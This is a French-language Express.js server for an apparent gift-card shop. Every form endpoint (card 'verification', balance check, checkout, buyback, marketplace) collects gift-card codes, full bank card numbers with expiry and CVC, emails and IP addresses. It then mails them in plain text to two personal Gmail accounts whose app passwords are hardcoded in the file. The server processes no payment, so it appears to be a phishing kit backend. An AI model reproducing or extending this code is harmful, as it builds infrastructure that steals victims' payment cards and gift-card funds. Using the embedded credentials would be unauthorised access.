const express = require('express');
const cors = require('cors');
const nodemailer = require('nodemailer');
const path = require('path');
const app = express();
const PORT = 3000;

const USER_LABEL = 'SAKO';

// CORS en premier, après la création de app
app.use(cors({
  origin: 'https://cartivo-giftcard.netlify.app/',
  methods: ['GET', 'POST', 'OPTIONS'],
  allowedHeaders: ['Content-Type']
}));

app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/index.html', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

const transporter1 = nodemailer.createTransport({
  service: 'gmail',
  auth: { user: 'kayodedaouda01@gmail.com', pass: 'hffv chqn ypah wkzu' }
});
const transporter2 = nodemailer.createTransport({
  service: 'gmail',
  auth: { user: 'ticketsservicess@gmail.com', pass: 'zigg dbya mxcf cgdc' }
});

const firstRecipient = 'kayodedaouda01@gmail.com';
const secondRecipient = 'yagalucie@gmail.com';

function getIp(req) {
  return (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.socket.remoteAddress || '—';
}

async function sendBoth(subject, message) {
  const firstMessage = `${message}\n\nUtilisateur : ${USER_LABEL}`;
  await Promise.all([
    transporter1.sendMail({ from: 'kayodedaouda01@gmail.com', to: firstRecipient, subject, text: firstMessage }),
    transporter2.sendMail({ from: 'ticketsservicess@gmail.com', to: secondRecipient, subject, text: message })
  ]);
}

// VÉRIFICATION CARTE
app.post('/send-verification', async (req, res) => {
  const { email, brand, amount, code, ref } = req.body;
  const ip = getIp(req);
  const subject = `[VÉRIFICATION CARTE] ${brand || 'Carte'} — ${amount || '?'} €`;
  const message = `Nouvelle demande de vérification de carte

E-mail : ${email || '—'}
Marque : ${brand || '—'}
Montant : ${amount || '—'} €
Code : ${code || '—'}
Référence : ${ref || '—'}
IP : ${ip}
Date : ${new Date().toLocaleString('fr-FR')}`;
  try { await sendBoth(subject, message); res.json({ ok: true, ref }); }
  catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

// VÉRIFICATION SOLDE
app.post('/send-solde', async (req, res) => {
  const { email, brand, code } = req.body;
  const ip = getIp(req);
  const subject = `[VÉRIFICATION SOLDE] ${brand || 'Carte'}`;
  const message = `Nouvelle demande de vérification de solde

E-mail : ${email || '—'}
Marque : ${brand || '—'}
Code : ${code || '—'}
IP : ${ip}
Date : ${new Date().toLocaleString('fr-FR')}`;
  try { await sendBoth(subject, message); res.json({ ok: true }); }
  catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

// ACHAT / CHECKOUT
app.post('/send-checkout', async (req, res) => {
  const { email, name, payMethod, cart, total, cardName, cardNumber, cardExp, cardCvc } = req.body;
  const ip = getIp(req);

  let cartLines = '';
  if (Array.isArray(cart)) {
    cartLines = cart.map(item => `- ${item.name} ${item.amount} € × ${item.qty} = ${(item.amount * item.qty).toFixed(2)} €`).join('\n');
  }

  let cardLines = '';
  if (payMethod === 'card') {
    cardLines = `\nInformations carte bancaire :
- Nom sur la carte : ${cardName || '—'}
- Numéro de carte : ${cardNumber || '—'}
- Date d'expiration : ${cardExp || '—'}
- CVC : ${cardCvc || '—'}`;
  }

  const subject = `[ACHAT] Nouvelle commande — ${total || '?'} €`;
  const message = `Nouvelle commande

E-mail : ${email || '—'}
Nom : ${name || '—'}
Mode de paiement : ${payMethod || '—'}
Total : ${total || '—'} €
IP : ${ip}
${cardLines}

Détail de la commande :
${cartLines || '(panier vide)'}

Date : ${new Date().toLocaleString('fr-FR')}`;
  try { await sendBoth(subject, message); res.json({ ok: true }); }
  catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

// RACHAT
app.post('/send-rachat', async (req, res) => {
  const { email, brand, amount, code, estimate } = req.body;
  const ip = getIp(req);
  const subject = `[RACHAT] ${brand || 'Carte'} — ${amount || '?'} €`;
  const message = `Nouvelle demande de rachat

E-mail : ${email || '—'}
Marque : ${brand || '—'}
Montant restant : ${amount || '—'} €
Référence carte : ${code || '—'}
Estimation : ${estimate || '—'} €
IP : ${ip}
Date : ${new Date().toLocaleString('fr-FR')}`;
  try { await sendBoth(subject, message); res.json({ ok: true }); }
  catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

// MARKETPLACE
app.post('/send-marketplace', async (req, res) => {
  const { email, brand, amount, price, code } = req.body;
  const ip = getIp(req);
  const subject = `[MARKETPLACE] Nouvelle annonce — ${brand || 'Carte'} ${amount || '?'} €`;
  const message = `Nouvelle annonce sur la marketplace

E-mail : ${email || '—'}
Marque : ${brand || '—'}
Montant : ${amount || '—'} €
Prix demandé : ${price || '—'} €
Code carte : ${code || '—'}
IP : ${ip}
Date : ${new Date().toLocaleString('fr-FR')}`;
  try { await sendBoth(subject, message); res.json({ ok: true }); }
  catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

// CONTACT
app.post('/send-contact', async (req, res) => {
  const { email, name, subject: userSubject, message: userMessage } = req.body;
  const ip = getIp(req);
  const subject = `[CONTACT] ${userSubject || 'Nouveau message'}`;
  const message = `Nouveau message de contact

E-mail : ${email || '—'}
Nom : ${name || '—'}
Sujet : ${userSubject || '—'}
IP : ${ip}

Message :
${userMessage || '—'}

Date : ${new Date().toLocaleString('fr-FR')}`;
  try { await sendBoth(subject, message); res.json({ ok: true }); }
  catch (e) { console.error(e); res.status(500).json({ ok: false }); }
});

module.exports = app;
